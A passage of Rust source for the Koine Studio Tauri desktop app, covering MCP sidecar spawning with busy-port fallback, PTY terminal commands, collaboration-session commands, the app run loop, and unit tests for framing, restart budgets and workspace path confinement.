                .stdout(Stdio::null())
                .stderr(Stdio::piped());

            let mut child = cmd
                .spawn()
                .map_err(|e| format!("failed to spawn MCP server: {e}"))?;
            let stderr = child.stderr.take().ok_or("no stderr on MCP child")?;
            *child_guard = Some(child);

            // Reader thread: scrape the endpoint into shared state, then keep draining stderr so the
            // pipe never fills and blocks the server. Owns a clone of the Arc (State isn't 'static).
            let endpoint = state.endpoint.clone();
            std::thread::spawn(move || {
                let mut reader = BufReader::new(stderr);
                let mut line = String::new();
                loop {
                    line.clear();
                    match reader.read_line(&mut line) {
                        Ok(0) | Err(_) => break, // EOF or read error: the child is gone
                        Ok(_) => {
                            if let Some(url) = parse_mcp_endpoint(&line) {
                                if let Ok(mut g) = endpoint.lock() {
                                    *g = Some(url);
                                }
                            }
                        }
                    }
                }
            });
        }
    }

    // Wait (bounded) for the announce line; the server binds in well under a second, so this returns
    // promptly. Bail out early if the child has already exited (e.g. it couldn't bind a busy port) —
    // it will never announce, so waiting the full budget would just delay the fallback.
    for _ in 0..100 {
        if let Ok(g) = state.endpoint.lock() {
            if let Some(url) = g.as_ref() {
                return Ok(Some(url.clone()));
            }
        }
        if let Ok(mut g) = state.child.lock() {
            let exited = matches!(g.as_mut().map(|c| c.try_wait()), Some(Ok(Some(_))));
            if exited {
                // The child exited before announcing (e.g. it couldn't bind a busy port). Reap it and
                // clear the slot so a stale dead child can't poison the next attempt — which would see
                // `child.is_some()`, skip the respawn, and wedge (notably for port 0, whose caller has
                // no fallback retry to reap it).
                if let Some(mut dead) = g.take() {
                    let _ = dead.wait();
                }
                drop(g);
                if let Ok(mut e) = state.endpoint.lock() {
                    *e = None;
                }
                return Ok(None); // the child exited before announcing — stop waiting
            }
        }
        std::thread::sleep(Duration::from_millis(100));
    }

    // Timed out with no announce line: the child is alive but wedged. Reap it (and clear the scraped
    // endpoint) so the next attempt respawns from a clean slot instead of skipping on a stale child.
    kill_mcp_child(state);
    Ok(None)
}

/// Whether a cached endpoint (resolved for `info.requested_port`) may be reused verbatim for a fresh
/// request for `port` on this predicate ALONE — the non-fallback fast path. Reuse only on an exact,
/// non-fallback match: a different `port` — the JSON-apply path (#947) — must move the server. Port
/// `0` (OS-assigned) is a wildcard: a caller asking for "whatever's running" reuses a live non-fallback
/// endpoint. The port is the sidecar's identity, so it belongs in the cache key. Deliberately stays
/// pure and blind to a lingering `fallback`; [`endpoint_action`] layers that (conditional) case on top
/// so this predicate's own truth-table tests never have to change.
fn can_reuse_cached_endpoint(info: &McpEndpointInfo, port: u16) -> bool {
    !info.fallback && (port == 0 || info.requested_port == port)
}

/// True if `port` (non-zero) can be bound on loopback right now — i.e. the originally-requested
/// port has freed up, so a lingering fallback should self-heal instead of being reused verbatim.
/// `port == 0` (the OS-assigned wildcard) is never "freed" in this sense, so it always reads false.
/// The probe listener is dropped immediately on success, releasing the port before the sidecar
/// re-binds it (a small TOCTOU window — see `mcp_endpoint`'s doc comment).
fn requested_port_is_free(port: u16) -> bool {
    port != 0 && std::net::TcpListener::bind((std::net::Ipv4Addr::LOCALHOST, port)).is_ok()
}

/// What `mcp_endpoint` should do with a cached `info` for a fresh request on `port`.
#[derive(Debug, PartialEq, Eq)]
enum EndpointAction {
    /// Return the cached endpoint verbatim — no teardown, no respawn.
    Reuse,
    /// Tear the sidecar down and (re)spawn it for `port`.
    Teardown,
}

/// The cached-`info` decision `mcp_endpoint` acts on, factored out as a pure function so its truth
/// table is unit-testable without a Tauri `State` (`mcp_endpoint` itself can't be called directly in
/// a `#[test]`). `port_is_free` is the caller-supplied result of [`requested_port_is_free`] — callers
/// should short-circuit that bind probe to when it can actually change the outcome (a fallback for
/// THIS port), since this function re-checks the same guard and a probe on an irrelevant port would
/// just be wasted work.
///
/// - A non-fallback exact/wildcard match ([`can_reuse_cached_endpoint`]) ⇒ `Reuse` (unchanged fast path).
/// - A lingering `fallback` for the SAME concrete port, still busy ⇒ `Reuse` — the churn fix this
///   issue adds: don't tear down and respawn every call while the real port stays busy.
/// - That same fallback once the port frees, or a fallback for a DIFFERENT port, or port `0` against
///   a fallback (the wildcard is never "freed") ⇒ `Teardown`, self-healing onto the real port.
fn endpoint_action(info: &McpEndpointInfo, port: u16, port_is_free: bool) -> EndpointAction {
    if can_reuse_cached_endpoint(info, port) {
        return EndpointAction::Reuse;
    }
    if info.fallback && port != 0 && info.requested_port == port && !port_is_free {
        return EndpointAction::Reuse;
    }
    EndpointAction::Teardown
}

/// Lazily start the `koine mcp --http` sidecar (idempotent) on `port` and return the endpoint it bound
/// (`0` = OS-assigned). If a specific (non-zero) `port` never comes up — the child exits, or the wait
/// times out, with no announce line — it is most likely busy: the dead child is reaped and the server is
/// respawned ONCE on an OS-assigned port (`0`), flagged as a `fallback` so the UI can warn that copied
/// client configs are stale. A resolved endpoint is cached in `McpState`, **keyed on the requested
/// port** ([`can_reuse_cached_endpoint`]): a repeat call for the SAME port reuses the running server
/// verbatim (no re-spawn, no re-wait), but a call for a DIFFERENT port — the JSON-settings apply path,
/// which changes `mcp.port` without an `mcp_stop` (#947) — tears the sidecar down and moves it to the
/// new port. A lingering `fallback` for the SAME port is reused verbatim too, as long as a cheap
/// loopback bind-probe ([`requested_port_is_free`]) says the real port is still busy — this is the
/// churn fix (#958): callers may resolve the endpoint repeatedly (the assistant once resolved it on
/// every tool call), so without this a busy configured port meant a teardown+respawn on EVERY call. The probe runs
/// under the held `resolving` lock, so it can't race our own teardown/spawn; the moment it reports the
/// port free, [`endpoint_action`] falls through to the self-heal teardown+respawn below (#947). The
/// browser backend never calls this (its `Platform.mcpEndpoint` returns null without touching IPC), so
/// a desktop-only affordance can gate purely on the resolved value.
#[tauri::command]
fn mcp_endpoint(port: u16, state: State<'_, McpState>) -> Result<Option<McpEndpointInfo>, String> {
    // Serialize resolution: the busy-port fallback reaps the child and respawns across two spawn/wait
    // calls, so two concurrent callers must not interleave (they would kill each other's servers). The
    // second caller blocks here, then falls through to the cached-`info` fast path below.
    let _resolving = state.resolving.lock().map_err(|e| e.to_string())?;

    // Idempotent fast path — reuse the running server verbatim when the cached endpoint still matches
    // what's being asked for (exact non-fallback match, or a same-port fallback while the real port
    // stays busy — see `endpoint_action`'s doc comment). Anything else must MOVE the server: tear the
    // sidecar down (via the non-reentrant `teardown_sidecar`, safe under the held `resolving` lock) and
    // fall through to a fresh spawn on `port`.
    let mut needs_teardown = false;
    if let Ok(g) = state.info.lock() {
        if let Some(info) = g.as_ref() {
            // Only probe the port when it could actually change the outcome (a fallback for THIS
            // port) — `&&` short-circuits, so every other cached-`info` shape skips the bind syscall.
            let port_is_free = info.fallback
                && port != 0
                && info.requested_port == port
                && requested_port_is_free(port);
            match endpoint_action(info, port, port_is_free) {
                EndpointAction::Reuse => return Ok(Some(info.clone())),
                EndpointAction::Teardown => needs_teardown = true,
            }
        }
    }
    if needs_teardown {
        teardown_sidecar(&state);
    }

    // First attempt: the requested port.
    if let Some(url) = spawn_and_wait_for_endpoint(&state, port)? {
        let info = McpEndpointInfo {
            url,
            requested_port: port,
            fallback: false,
        };
        if let Ok(mut g) = state.info.lock() {
            *g = Some(info.clone());
        }
        return Ok(Some(info));
    }

    // The requested port didn't come up — `spawn_and_wait_for_endpoint` already reaped the dead child,
    // so the slot is clean. A specific (non-zero) port is most likely busy, so retry ONCE on an
    // OS-assigned port, flagged as a fallback.
    if port != 0 {
        if let Some(url) = spawn_and_wait_for_endpoint(&state, 0)? {
            let info = McpEndpointInfo {
                url,
                requested_port: port,
                fallback: true,
            };
            if let Ok(mut g) = state.info.lock() {
                *g = Some(info.clone());
            }
            return Ok(Some(info));
        }
    }

    Ok(None)
}

/// Stop the MCP sidecar, forget its scraped URL, and drop the cached endpoint info so the next
/// `mcp_endpoint` re-spawns a fresh server. Idempotent and safe when nothing is running. Takes
/// `state.resolving` so a stop can't interleave with an in-flight `mcp_endpoint` resolve, then routes
/// the teardown through the shared [`teardown_sidecar`] helper. Best-effort: it always reaps the child
/// and returns `Ok(())`.
#[tauri::command]
fn mcp_stop(state: State<'_, McpState>) -> Result<(), String> {
    // `resolving` guards a `()` — no data invariant to corrupt — so recover from a poisoned lock and
    // proceed rather than bail: a Stop must ALWAYS tear the sidecar down (reap the child, clear the
    // cache), even after an unrelated panic. Mirrors the `unwrap_or_else(|e| e.into_inner())` recovery
    // used elsewhere in this file, and preserves the pre-#947 guarantee that `mcp_stop` never fails.
    let _resolving = state.resolving.lock().unwrap_or_else(|e| e.into_inner());
    teardown_sidecar(&state);
    Ok(())
}

// --- terminal PTY commands --------------------------------------------------

/// Open a PTY, spawn the user's shell into it (rooted at `cwd` when given), and start the reader
/// thread that relays output as `pty://data`. Idempotent: holding the `child` lock across the whole
/// check-spawn-store means two concurrent calls cannot both pass the guard and open duplicate
/// terminals (the second blocks until the first stores `Some`, then returns early).
///
/// `shell_args` is the optional caller-supplied shell-args override (the Studio `terminal.shellArgs`
/// setting, #467); the frontend sends it only when the user configured one, so `None`/empty keeps the
/// default `["-l"]` login shell (#462). What the webview can choose is bounded by
/// [`build_shell_command`]: host-resolved shell, allowlisted args, an opened-root `cwd`, a scrubbed
/// environment (#2082).
#[tauri::command]
fn pty_start(
    app: AppHandle,
    state: State<'_, PtyState>,
    cwd: Option<String>,
    shell_args: Option<Vec<String>>,
) -> Result<(), String> {
    let mut child_guard = state.child.lock().map_err(|e| e.to_string())?;
    if child_guard.is_some() {
        return Ok(());
    }

    // Resolve the shell: `$SHELL` first, then — for a Finder/Dock launch whose stripped GUI env has
    // no `$SHELL` — the user's shell recovered from the password database, then `/bin/sh`. On Unix the
    // chosen shell is spawned as a login shell (`-l`) unless the caller overrode the args (#467); on
    // Windows this yields `cmd` with no extra args. Refused before any PTY is opened (#2082).
    let passwd_shell = passwd_login_shell();
    let cmd = build_shell_command(
        cwd.as_deref(),
        shell_args.as_deref(),
        std::env::var("SHELL").ok().as_deref(),
        passwd_shell.as_deref(),
        std::env::vars(),
    )?;

    // A fresh start clears any prior shutdown intent so the reader reports a real exit code, and any
    // leftover pause from a previous session (#441) so the new reader isn't born parked.
    state.shutting_down.store(false, Ordering::SeqCst);
    set_pty_paused(&state.paused, false);

    // Open the PTY pair at a conventional default size; the frontend re-syncs it via `pty_resize`
    // as soon as the terminal element is measured.
    let pty_system = native_pty_system();
    let pair = pty_system
        .openpty(PtySize {
            rows: 24,
            cols: 80,
            pixel_width: 0,
            pixel_height: 0,
        })
        .map_err(|e| format!("failed to open pty: {e}"))?;

    let child = pair
        .slave
        .spawn_command(cmd)
        .map_err(|e| format!("failed to spawn shell: {e}"))?;
    // Drop the slave now the child holds it: otherwise our retained slave handle would keep the PTY
    // open and the reader would never see EOF when the shell exits.
    drop(pair.slave);

    let reader = pair
        .master
        .try_clone_reader()
        .map_err(|e| format!("failed to clone pty reader: {e}"))?;
    let writer = pair
        .master
        .take_writer()
        .map_err(|e| format!("failed to take pty writer: {e}"))?;

    // Store the handles, then store the child while still holding its guard => the start is atomic.
    *state.writer.lock().map_err(|e| e.to_string())? = Some(writer);
    *state.master.lock().map_err(|e| e.to_string())? = Some(pair.master);
    *child_guard = Some(child);

    spawn_pty_reader_thread(
        app.clone(),
        reader,
        state.shutting_down.clone(),
        state.paused.clone(),
    );

    Ok(())
}

/// Feed keystrokes (or pasted text) to the shell by writing the bytes to the PTY master. Errors if
/// the terminal has not been started.
#[tauri::command]
fn pty_write(state: State<'_, PtyState>, data: String) -> Result<(), String> {
    let mut guard = state.writer.lock().map_err(|e| e.to_string())?;
    let writer = guard.as_mut().ok_or("PTY not started")?;
    writer
        .write_all(data.as_bytes())
        .map_err(|e| e.to_string())?;
    writer.flush().map_err(|e| e.to_string())?;
    Ok(())
}

/// Resize the PTY so the shell (and full-screen TUIs) re-flow to the new viewport. Errors if the
/// terminal has not been started.
#[tauri::command]
fn pty_resize(state: State<'_, PtyState>, cols: u16, rows: u16) -> Result<(), String> {
    let guard = state.master.lock().map_err(|e| e.to_string())?;
    let master = guard.as_ref().ok_or("PTY not started")?;
    master
        .resize(PtySize {
            rows,
            cols,
            pixel_width: 0,
            pixel_height: 0,
        })
        .map_err(|e| format!("failed to resize pty: {e}"))?;
    Ok(())
}

/// Flip the reader's flow-control gate (#441) and wake it if it is parked: `true` makes the reader park
/// before its next read (`pty_pause`); `false` lets it drain again (`pty_resume`/`pty_start`/`pty_stop`).
/// Always `notify`s so a parked reader is released even when clearing the flag.
fn set_pty_paused(paused: &(Mutex<bool>, Condvar), value: bool) {
    let (lock, cv) = paused;
    if let Ok(mut g) = lock.lock() {
        *g = value;
    }
    cv.notify_all();
}

/// Flow control (#441): pause draining the PTY. The reader parks before its next read, so the kernel
/// PTY buffer fills and the shell blocks on write — backpressure when the renderer falls behind. A
/// no-op when nothing is running (the flag is simply read by the next reader thread).
#[tauri::command]
fn pty_pause(state: State<'_, PtyState>) -> Result<(), String> {
    set_pty_paused(&state.paused, true);
    Ok(())
}

/// Flow control (#441): resume draining the PTY once the renderer has caught up. Wakes a parked reader.
/// Idempotent and safe to call when not paused.
#[tauri::command]
fn pty_resume(state: State<'_, PtyState>) -> Result<(), String> {
    set_pty_paused(&state.paused, false);
    Ok(())
}

/// Intentional shutdown: arm the no-reap flag, drop the writer (so the shell sees stdin EOF), kill
/// the child to be certain it exits, and drop the master. The reader thread then emits `pty://exit`
/// (code 0). Idempotent and safe to call when nothing is running.
///
/// All three handles are cleared via [`take_pty_child_and_clear_handles`], which holds the `child`
/// lock across the entire teardown so a concurrent [`pty_start`] (which takes `child` first) can
/// never install fresh `writer`/`master` handles that this function then clobbers (#829). The
/// returned child is reaped (kill + wait) **outside** the lock so a new shell isn't delayed.
#[tauri::command]
fn pty_stop(state: State<'_, PtyState>) -> Result<(), String> {
    state.shutting_down.store(true, Ordering::SeqCst);
    // Release a paused reader (#441) so it wakes, sees the killed child's EOF, and exits cleanly
    // instead of staying parked forever.
    set_pty_paused(&state.paused, false);
    // Route teardown through the serialized helper so the `child` lock is held continuously
    // while `writer`/`master` are cleared (#829, #830).  This serializes against `pty_start`
    // (which takes the `child` lock first), preventing a racing start from having its freshly
    // installed child reaped or its handles clobbered.  Reap the returned child outside the lock.
    if let Some(mut child) =
        take_pty_child_and_clear_handles(&state.child, &state.writer, &state.master)
    {
        let _ = child.kill();
        let _ = child.wait();
    }
    Ok(())
}

// --- real-time collaboration (#481) -----------------------------------------------------------
//
// The session broker itself lives in `collab.rs` (pure registry + fan-out, plus the TCP plumbing
// that carries frames between machines). This is only the Tauri skin over it: one command per
// `CollabTransport` method in `src/host/types.ts`, and one `collab://*` event per callback, exactly
// as `pty_*`/`pty://*` front the PTY.

/// The one collaboration session this window is in, if any.
enum ActiveCollab {
    /// This process brokers the session and owns the canonical document.
    Hosted(collab::HostedSession),
    /// Someone else brokers it — the session creator's desktop, or a configured relay.
    Remote(collab::RemoteSession),
}

#[derive(Default)]
struct CollabState {
    session: Mutex<Option<ActiveCollab>>,
}

/// Turns the frames addressed to this participant into the `collab://*` events the frontend listens
/// on. `Admitted`/`Rejected` never arrive here — they are the handshake, and the handshake is the
/// `collab_start` command's return value.
struct CollabEventSink {
    app: AppHandle,
}

impl collab::LocalSink for CollabEventSink {
    fn deliver(&self, frame: collab::ServerFrame) {
        let _ = match frame {
            collab::ServerFrame::Update { update } => self.app.emit("collab://update", update),
            collab::ServerFrame::Restart { frame } => self.app.emit("collab://restart", frame),
            collab::ServerFrame::Presence { presence } => {
                self.app.emit("collab://presence", presence)
            }
            collab::ServerFrame::PeerJoin { peer } => self.app.emit("collab://peer-join", peer),
            collab::ServerFrame::PeerLeave { participant_id } => {
                self.app.emit("collab://peer-leave", participant_id)
            }
            collab::ServerFrame::Admitted { .. } | collab::ServerFrame::Rejected { .. } => Ok(()),
        };
    }
}

fn end_collab_session(state: &CollabState) {
    // Take it out under the lock and drop it OUTSIDE, so teardown (which joins threads that may
    // themselves want the broker) never runs while this lock is held.
    let taken = state.session.lock().ok().and_then(|mut g| g.take());
    drop(taken);
}

/// Create or join a collaboration session. `mode` is `create` or `join`, mirroring
/// `CollabSessionRequest.mode`; re-starting an existing session is how the frontend reconnects, so
/// any session already open is torn down first.
///
/// `bind_address` is the interface the session listens on AND the address advertised in the join
/// token — it defaults to loopback, so inviting the LAN in is a deliberate act, never a side effect
/// of clicking "start session". When `relay` is set, that relay brokers instead of this host, and it
/// must be `host:port/<public-key>`: every connection is Noise-encrypted against a key the dialler
/// pins, so there is no way to reach an unauthenticated broker (#1811, ADR 0017).
#[tauri::command]
fn collab_start(
    app: AppHandle,
    state: State<'_, CollabState>,
    mode: String,
    token: Option<String>,
    identity: collab::Participant,
    bind_address: Option<String>,
    relay: Option<String>,
) -> Result<collab::SessionInfo, String> {
    end_collab_session(&state);

    let sink: Arc<dyn collab::LocalSink> = Arc::new(CollabEventSink { app });
    let relay = relay
        .map(|r| r.trim().to_string())
        .filter(|r| !r.is_empty());

    let session = match mode.as_str() {
        "create" => match relay {
            Some(relay) => ActiveCollab::Remote(collab::create_via_relay(&relay, identity, sink)?),
            None => {
                let bind = bind_address
                    .map(|b| b.trim().to_string())
                    .filter(|b| !b.is_empty())
                    .unwrap_or_else(|| "127.0.0.1".to_string());
                ActiveCollab::Hosted(collab::host_session(&bind, identity, sink)?)
            }
        },
        // A join always dials the broker the token names — which is the relay's address when the
        // session was opened on one, so there is nothing to branch on here.
        "join" => {
            let token = token.unwrap_or_default();
            ActiveCollab::Remote(collab::join_session(&token, identity, sink)?)
        }
        _ => return Err("unknown collaboration mode".to_string()),
    };

    let info = match &session {
        ActiveCollab::Hosted(hosted) => hosted.info.clone(),
        ActiveCollab::Remote(remote) => remote.info.clone(),
    };
    if let Ok(mut guard) = state.session.lock() {
        *guard = Some(session);
    }
    Ok(info)
}

#[tauri::command]
fn collab_send(state: State<'_, CollabState>, update: Vec<u8>) -> Result<(), String> {
    match state.session.lock().ok().as_deref() {
        Some(Some(ActiveCollab::Hosted(hosted))) => hosted.send_update(update),
        Some(Some(ActiveCollab::Remote(remote))) => remote.send_update(update),
        // Sending outside a session is inert, not an error: the transport contract says a stopped
        // transport swallows sends rather than throwing at the editor.
        _ => {}
    }
    Ok(())
}

#[tauri::command]
fn collab_send_restart(state: State<'_, CollabState>, frame: Vec<u8>) -> Result<(), String> {
    match state.session.lock().ok().as_deref() {
        Some(Some(ActiveCollab::Hosted(hosted))) => hosted.send_restart(frame),
        Some(Some(ActiveCollab::Remote(remote))) => remote.send_restart(frame),
        _ => {}
    }
    Ok(())
}

#[tauri::command]
fn collab_send_presence(
    state: State<'_, CollabState>,
    presence: collab::Presence,
) -> Result<(), String> {
    match state.session.lock().ok().as_deref() {
        Some(Some(ActiveCollab::Hosted(hosted))) => hosted.send_presence(presence),
        Some(Some(ActiveCollab::Remote(remote))) => remote.send_presence(presence),
        _ => {}
    }
    Ok(())
}

#[tauri::command]
fn collab_leave(state: State<'_, CollabState>) -> Result<(), String> {
    end_collab_session(&state);
    Ok(())
}

/// Return the application version (from Cargo metadata) so the About panel can
/// display it.
#[tauri::command]
fn app_version() -> String {
    env!("CARGO_PKG_VERSION").to_string()
}

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    tauri::Builder::default()
        .plugin(tauri_plugin_opener::init())
        .plugin(tauri_plugin_dialog::init())
        .manage(LspState::default())
        .manage(McpState::default())
        .manage(PtyState::default())
        .manage(CollabState::default())
        .manage(acp::AcpState::default())
        .setup(|app| {
            // The opened-roots registry (#2058): persisted picks plus the host's own workspace
            // locations, all derived from the app's standard directories.
            {
                let paths = app.path();
                roots::init_host(
                    paths.document_dir().ok(),
                    paths.app_data_dir().ok(),
                    paths.app_config_dir().ok(),
                );
            }
            // Make the Koine logo show in the macOS Dock even under `tauri dev`
            // (an unbundled run has no Info.plist/icns to source it from).
            #[cfg(target_os = "macos")]
            {
                set_macos_dock_icon();
                build_app_menu(app)?;
            }
            let _ = app;
            Ok(())
        })
        // Open the Help-menu links in the user's browser. Other menu items use
        // predefined native roles and need no handling here.
        .on_menu_event(|_app, event| match event.id().as_ref() {
            "help-docs" => {
                let _ = tauri_plugin_opener::open_url(
                    "https://atypical-consulting.github.io/Koine/",
                    None::<&str>,
                );
            }
            "help-repo" => {
                let _ = tauri_plugin_opener::open_url(
                    "https://github.com/Atypical-Consulting/Koine",
                    None::<&str>,
                );
            }
            _ => {}
        })
        .invoke_handler(tauri::generate_handler![
            lsp_start,
            lsp_send,
            lsp_stop,
            acp::acp_start,
            acp::acp_send,
            acp::acp_stop,
            acp::acp_approved_list,
            acp::acp_revoke,
            acp::acp_terminal_create,
            acp::acp_terminal_output,
            acp::acp_terminal_wait,
            acp::acp_terminal_kill,
            acp::acp_terminal_release,
            mcp_endpoint,
            mcp_stop,
            pty_start,
            pty_write,
            pty_resize,
            pty_pause,
            pty_resume,
            pty_stop,
            collab_start,
            collab_send,
            collab_send_restart,
            collab_send_presence,
            collab_leave,
            app_version,
            pick_folder,
            pick_save_path,
            adopt_recent_folders,
            list_koi_files,
            read_text_file,
            write_text_file,
            git_log_for_range,
            write_bytes,
            list_entries,
            list_dir,
            create_file,
            create_folder,
            rename_entry,
            delete_entry,
            move_entry,
            git_status,
            git_diff,
            git_numstat,
            git_stage,
            git_unstage,
            git_discard,
            git_commit,
            git_push,
            git_fetch,
            git_pull,
            git_revert,
            git_init,
            git_branches,
            git_checkout,
            git_log,
            git_clone
        ])
        .build(tauri::generate_context!())
        .expect("error while building tauri application")
        .run(|app_handle, event| {
            // On a clean exit, kill the MCP HTTP sidecar. The LSP child self-terminates (its piped
            // stdin hits EOF when this process goes away), but the MCP server is spawned with null
            // stdin and only watches for SIGTERM/Ctrl+C, so without this it would be orphaned and
            // keep holding its loopback port across Studio restarts. (A SIGKILL/crash can't be
            // intercepted here — the OS reaps it instead.)
            if let tauri::RunEvent::Exit = event {
                // Drop any live collaboration session so its listener and peer sockets close with
                // the app rather than outliving the window that opened them.
                end_collab_session(&app_handle.state::<CollabState>());
                // Take the child out in one statement so the lock guard (which borrows `state`) is
                // released before `state` is dropped, then kill the now-owned process.
                let taken = app_handle
                    .state::<McpState>()
                    .child
                    .lock()
                    .ok()
                    .and_then(|mut g| g.take());
                if let Some(mut c) = taken {
                    let _ = c.kill();
                    let _ = c.wait();
                }
            }
        });
}

// --- tests ------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Cursor;

    #[cfg(unix)]
    #[test]
    fn duplicating_a_folder_copies_a_nested_symlink_as_a_link_not_its_target() {
        // #2058: a link inside the duplicated tree pointing OUTSIDE the workspace must not pull the
        // outside content into the copy.
        let base = std::env::temp_dir().join(format!("koine_copylink_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let ws = base.join("ws");
        std::fs::create_dir_all(ws.join("a")).unwrap();
        std::fs::create_dir_all(base.join("outside")).unwrap();
        std::fs::write(base.join("outside/secret.txt"), "secret").unwrap();
        std::os::unix::fs::symlink("../../outside", ws.join("a/link")).unwrap();
        let ws_s = ws.to_string_lossy().into_owned();
        let token = ws.join("a").to_string_lossy().into_owned();

        move_entry(ws_s.clone(), token, ws_s, "b".into(), true).unwrap();

        let copied = ws.join("b/link");
        let meta = std::fs::symlink_metadata(&copied).unwrap();
        assert!(
            meta.file_type().is_symlink(),
            "the link was followed and its target copied in"
        );
        assert_eq!(
            std::fs::read_link(&copied).unwrap(),
            std::path::Path::new("../../outside")
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn workspace_commands_refuse_a_root_that_was_never_opened() {
        // The test registry seeds only the temp dir, so its PARENT is a folder nobody opened (#2058).
        let forged = std::env::temp_dir()
            .parent()
            .expect("temp dir has a parent")
            .to_string_lossy()
            .into_owned();
        let token = std::env::temp_dir()
            .join("x.koi")
            .to_string_lossy()
            .into_owned();
        let refused = |r: Result<(), String>| {
            let e = r.expect_err("a forged root must be refused");
            assert!(e.contains("not an opened workspace folder"), "{e}");
        };
        refused(list_entries(forged.clone()).map(|_| ()));
        refused(list_koi_files(forged.clone()).map(|_| ()));
        refused(create_file(forged.clone(), "a.koi".into(), String::new()).map(|_| ()));
        refused(create_folder(forged.clone(), "d".into()).map(|_| ()));
        refused(delete_entry(forged.clone(), token.clone()));
        refused(rename_entry(forged.clone(), token.clone(), "y.koi".into()).map(|_| ()));
        refused(
            move_entry(forged.clone(), token, forged.clone(), "z.koi".into(), true).map(|_| ()),
        );
        refused(run_git(&forged, &["status"]).map(|_| ()));
    }

    #[test]
    fn raw_path_sinks_refuse_a_path_outside_every_opened_root() {
        // The temp dir's PARENT is outside the test registry's only root (#2076). The gate refuses
        // before any I/O, so nothing is written there.
        let outside = std::env::temp_dir()
            .parent()
            .expect("temp dir has a parent")
            .join("koine-2076-refused.koi")
            .to_string_lossy()
            .into_owned();
        let refused = |r: Result<(), String>| {
            let e = r.expect_err("a path outside every opened root must be refused");
            assert!(e.contains("not under an opened workspace folder"), "{e}");
        };
        refused(read_text_file(outside.clone()).map(|_| ()));
        refused(write_text_file(outside.clone(), String::new()));
        refused(write_bytes(outside, vec![1]));
    }
    use std::path::PathBuf;

    #[test]
    fn round_trip_ascii() {
        let payload = r#"{"jsonrpc":"2.0","id":1,"method":"initialize"}"#;
        let mut buf: Vec<u8> = Vec::new();
        write_frame(&mut buf, payload).unwrap();

        let as_str = String::from_utf8(buf.clone()).unwrap();
        assert!(as_str.starts_with(&format!("Content-Length: {}\r\n\r\n", payload.len())));

        let mut cur = Cursor::new(buf);
        let got = read_frame(&mut cur).unwrap();
        assert_eq!(got.as_deref(), Some(payload));
    }

    #[test]
    fn round_trip_utf8_byte_length() {
        let payload = "{\"msg\":\"caf\u{00e9} \u{2603}\"}"; // é + snowman
        assert!(payload.len() > payload.chars().count());
        let mut buf = Vec::new();
        write_frame(&mut buf, payload).unwrap();
        let header = format!("Content-Length: {}\r\n\r\n", payload.len());
        assert!(String::from_utf8(buf.clone()).unwrap().starts_with(&header));
        let mut cur = Cursor::new(buf);
        assert_eq!(read_frame(&mut cur).unwrap().as_deref(), Some(payload));
    }

    #[test]
    fn read_handles_split_reads() {
        // A reader that yields 1 byte at a time still reassembles.
        struct OneByteAtATime(Vec<u8>, usize);
        impl std::io::Read for OneByteAtATime {
            fn read(&mut self, out: &mut [u8]) -> std::io::Result<usize> {
                if self.1 >= self.0.len() || out.is_empty() {
                    return Ok(0);
                }
                out[0] = self.0[self.1];
                self.1 += 1;
                Ok(1)
            }
        }
        let payload = r#"{"a":1,"b":[1,2,3]}"#;
        let mut framed = Vec::new();
        write_frame(&mut framed, payload).unwrap();
        let mut reader = BufReader::new(OneByteAtATime(framed, 0));
        assert_eq!(read_frame(&mut reader).unwrap().as_deref(), Some(payload));
    }

    #[test]
    fn two_frames_back_to_back() {
        let a = r#"{"id":1}"#;
        let b = r#"{"id":2}"#;
        let mut buf = Vec::new();
        write_frame(&mut buf, a).unwrap();
        write_frame(&mut buf, b).unwrap();
        let mut cur = Cursor::new(buf);
        assert_eq!(read_frame(&mut cur).unwrap().as_deref(), Some(a));
        assert_eq!(read_frame(&mut cur).unwrap().as_deref(), Some(b));
        assert_eq!(read_frame(&mut cur).unwrap(), None); // clean EOF after last
    }

    #[test]
    fn clean_eof_returns_none() {
        let mut cur = Cursor::new(Vec::<u8>::new());
        assert_eq!(read_frame(&mut cur).unwrap(), None);
    }

    #[test]
    fn header_key_is_case_insensitive() {
        // A non-canonical casing (and an ignored extra header) must still parse.
        let body = r#"{"id":9}"#;
        let framed = format!(
            "CONTENT-LENGTH: {}\r\nContent-Type: application/vscode-jsonrpc\r\n\r\n{}",
            body.len(),
            body
        );
        let mut cur = Cursor::new(framed.into_bytes());
        assert_eq!(read_frame(&mut cur).unwrap().as_deref(), Some(body));
    }

    // --- supervision-decision tests -----------------------------------------

    #[test]
    fn restart_allowed_within_budget() {
        // First unexpected exit (0 attempts made) with a budget of 3 => restart.
        assert!(should_restart(false, 0, 3));
        assert!(should_restart(false, 1, 3));
        assert!(should_restart(false, 2, 3));
    }

    #[test]
    fn restart_denied_once_budget_exhausted() {
        // After 3 relaunches with a budget of 3, stop restarting.
        assert!(!should_restart(false, 3, 3));
        assert!(!should_restart(false, 4, 3));
    }

    #[test]
    fn shutdown_suppresses_restart_even_with_budget_left() {
        // An intentional shutdown must never restart, regardless of attempts left.
        assert!(!should_restart(true, 0, 3));
        assert!(!should_restart(true, 2, 3));
    }

    #[test]
    fn zero_budget_never_restarts() {
        // A retry budget of 0 disables auto-restart entirely.
        assert!(!should_restart(false, 0, 0));
    }

    #[test]
    fn app_version_matches_cargo_pkg_version() {
        assert_eq!(app_version(), env!("CARGO_PKG_VERSION"));
        assert!(!app_version().is_empty());
    }

    /// The desktop About dialog (`app_version` -> `CARGO_PKG_VERSION`), the packaged app
    /// (`tauri.conf.json` `version`), and the browser/status-bar chip must all show the SAME
    /// Koine release version, whose single source of truth is the repo-root
    /// `Directory.Build.props` `<Version>` (bumped by release-please). These drifted once —
    /// the crate sat at 0.17.7 while the release was 0.244.0, so the Settings/About chip on
    /// desktop silently reported the stale value. Guard against that regression here (runs in
    /// CI's `cargo test --locked`).
    #[test]
    fn studio_version_is_locked_to_the_koine_release_version() {
        let manifest = env!("CARGO_MANIFEST_DIR");

        let props = std::fs::read_to_string(format!("{manifest}/../../../Directory.Build.props"))
            .expect("read repo-root Directory.Build.props");
        // Match the real <Version>x.y.z</Version> element, not the `<Version>` mentioned in the
        // comment above it: the true value contains no `<` between the tags (mirrors the
        // `<Version>([^<]+)</Version>` regex vite.config.ts uses on the same file).
        let release = props
            .split("<Version>")
            .filter_map(|seg| seg.split_once("</Version>").map(|(v, _)| v.trim()))
            .find(|v| !v.contains('<'))
            .map(str::to_string)
